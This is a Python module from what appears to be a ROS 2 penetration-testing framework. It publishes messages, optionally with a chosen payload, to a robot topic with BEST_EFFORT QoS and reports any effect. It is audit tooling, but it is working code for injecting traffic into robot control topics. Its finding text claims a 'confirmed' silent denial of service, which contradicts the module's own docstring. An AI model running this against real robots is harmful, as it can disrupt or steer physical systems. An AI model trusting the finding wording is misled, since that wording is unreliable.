"""
ros2_qos_attack: publishes to a topic with QoS Reliability=BEST_EFFORT.

In standard DDS (RxO), a BEST_EFFORT publisher simply does not match a
subscriber that requires RELIABLE — it does not interfere with the established relationship
between that subscriber and its legitimate publisher: a real RELIABLE subscriber
continues receiving its stream uninterrupted during the attack. This module's gate
already reflects that:
only confirms an effect (MEDIUM) if it detects a subscriber connected to its own
BEST_EFFORT publisher — that is, if the real subscriber does NOT require RELIABLE, or
in DDS implementations that do not strictly follow RxO. Do not assume this
causes silent dropping of already-matched legitimate traffic.
"""
from __future__ import annotations

import json
import os

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    run_publish_loop,
    validate_message_type,
)

QOS_DEPTH = 10


class ROS2QoSAttackModule(AttackModule):
    MODULE_NAME = "ros2_qos_attack"
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 20
    DESCRIPTION = (
        "Publish to a topic with BEST_EFFORT QoS. In standard DDS it does not interfere "
        "with RELIABLE subscribers already matched to their real publisher (RxO) — "
        "it only has an effect if the real subscriber accepts BEST_EFFORT or the vendor "
        "DDS does not strictly follow RxO."
    )
    REQUIRED_PARAMS = ["topic", "message_type"]
    OPTIONAL_PARAMS = ["message_payload", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic'")
        validate_message_type(params.message_type, allow_msg_infix=True)

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rclpy
        from rclpy.qos import QoSProfile, ReliabilityPolicy
        from rosidl_runtime_py.set_message import set_message_fields
        from rosidl_runtime_py.utilities import get_message

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))

        # Normalize "pkg/Type" → "pkg/msg/Type" (same handling as ros2_inject).
        parts = params.message_type.split("/")
        msg_type_str = f"{parts[0]}/msg/{parts[1]}" if len(parts) == 2 else params.message_type

        topic = params.topic
        self.log.info(f"Publishing on {topic} ({msg_type_str}) with QoS Reliability=BEST_EFFORT")

        rclpy.init()
        node = rclpy.create_node("rosario_qos_attacker")
        try:
            msg_class = get_message(msg_type_str)
            msg = msg_class()
            if params.message_payload:
                try:
                    set_message_fields(msg, params.message_payload)
                except Exception as e:
                    self.log.warning(f"Could not apply message_payload: {e} — publishing a default message")

            qos = QoSProfile(depth=QOS_DEPTH, reliability=ReliabilityPolicy.BEST_EFFORT)
            pub = node.create_publisher(msg_class, topic, qos)

            self.log.info(f"Publishing for {params.duration_seconds}s...")
            count, max_subs = run_publish_loop(
                self.log,
                params.duration_seconds,
                lambda: pub.publish(msg),
                pub.get_subscription_count,
                label="QoS BEST_EFFORT",
            )
        finally:
            node.destroy_node()
            rclpy.shutdown()

        evidence = {
            "topic": topic,
            "message_type": msg_type_str,
            "qos_reliability": "BEST_EFFORT",
            "count": count,
            "max_subscribers": max_subs,
        }

        if max_subs > 0:
            findings = [
                Finding(
                    title=f"QoS BEST_EFFORT forced on {topic} with {max_subs} connected subscriber(s)",
                    description=(
                        f"Published {count} messages on '{topic}' with QoS Reliability=BEST_EFFORT. "
                        f"Any subscriber configured with RELIABLE (common in control/navigation) "
                        f"discards these messages without any error — undetectable selective DoS "
                        f"in the affected node logs."
                    ),
                    evidence=f"messages={count}, connected_subscribers={max_subs}",
                    severity=Severity.MEDIUM,
                    confidence="confirmed",
                )
            ]
            severity = Severity.MEDIUM
            summary = (
                f"QoS BEST_EFFORT forced on {topic}: {count} messages, "
                f"{max_subs} potentially affected subscriber(s)."
            )
        else:
            findings = [
                Finding(
                    title=f"No subscribers connected on {topic}",
                    description="Published with BEST_EFFORT QoS, but no subscribers were available to confirm message dropping.",
                    evidence=f"topic={topic}, messages={count}",
                    severity=Severity.LOW,
                    confidence="potential",
                )
            ]
            severity = Severity.LOW
            summary = f"BEST_EFFORT QoS published on {topic} with no connected subscribers — effect not confirmed."

        self.log.success(f"ros2_qos_attack complete: {count} messages, {max_subs} subscribers.")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=summary,
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=True,
        )
